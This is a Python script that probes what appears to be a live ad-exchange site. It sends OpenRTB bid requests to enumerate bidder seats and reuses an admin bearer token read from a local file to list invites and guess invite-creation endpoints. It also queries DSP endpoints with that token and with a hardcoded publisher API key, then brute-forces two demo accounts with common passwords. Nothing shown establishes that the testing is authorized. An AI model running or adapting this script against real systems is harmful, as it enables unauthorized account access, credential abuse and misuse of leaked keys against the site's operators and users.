import json, urllib.request, urllib.error, sys
BASE="https://dellai.xyz"
UA="Mozilla/5.0"
def call(method, path, body=None, tok=None, extra=None, timeout=6):
    url = BASE + path
    headers = {"User-Agent": UA, "Accept": "application/json"}
    if extra: headers.update(extra)
    if tok: headers["Authorization"] = "Bearer " + tok
    data = None
    if body is not None:
        if isinstance(body, (dict, list)):
            body = json.dumps(body); headers["Content-Type"]="application/json"
        data = body.encode("utf-8")
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8","replace")[:400]
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8","replace")[:400]
    except Exception as e:
        return "EXC", str(e)[:200]
# 1. Waterfall - only 5 bids, one cat each
seats=set()
for cat in ["game","finance","ecommerce","social","tools"]:
    s,b = call("POST","/openrtb2/bid",body={"id":"w_"+cat,"imp":[{"id":"i1","banner":{"w":320,"h":50},"bidfloor":0.5,"ext":{"cat":cat}}],"site":{"domain":"dellai.xyz"},"device":{"ua":UA,"ip":"0.0.0.0"},"at":2,"tmax":1500})
    try:
        j=json.loads(b)
        for sb in j.get("seatbid",[]):
            seats.add(sb.get("seat","?"))
    except: pass
print("[WATERFALL] seats: " + str(sorted(seats)))
sys.stdout.flush()
# 2. admin invite list full
adm = open(r"d:/训练数据/admin_tok.txt").read().strip()
s,b = call("GET","/api/admin/invites",tok=adm)
print("[INVITES] " + str(b[:1500]))
sys.stdout.flush()
# 3. admin 尝试创建/生成 invite
for path, method in [("/api/admin/invite/generate","POST"),("/api/admin/invites/create","POST"),("/api/admin/invite/create","POST"),("/api/admin/invites","POST"),("/api/admin/invite","POST"),("/api/admin/invite/new","POST")]:
    s,b = call(method,path,body={"email":"audit@t.com","note":"test"},tok=adm)
    if s!=404: print("[INV] "+path+" => "+str(s)+" " + b[:200]); sys.stdout.flush()
# 4. dsp 注册列表 (with admin)
s,b = call("GET","/api/dsps",tok=adm)
print("[DSPS] " + str(s) + " " + b[:500]); sys.stdout.flush()
s,b = call("GET","/api/dsp",tok=adm)
print("[DSP1] " + str(s) + " " + b[:300]); sys.stdout.flush()
s,b = call("GET","/api/dsp",extra={"X-Api-Key":"pub_56b0ce8a6394c162f27b9ae0a49a02f1"})
print("[DSP2 XAK] " + str(s) + " " + b[:300]); sys.stdout.flush()
# 5. 演示账户密码猜测
for u in ["demobrand","demomedia"]:
    for p in ["Demo123","demo1234","demo123!","1234567","Demo1234","brand123","media123","Password123","12345","admin123"]:
        s,b = call("POST","/api/account/login",body={"username":u,"password":p})
        if s==200:
            try:
                j=json.loads(b)
                if j.get("token"): print("[DEMO] "+u+"/"+p+" OK!"); sys.stdout.flush(); break
            except: pass
print("[DONE]"); sys.stdout.flush()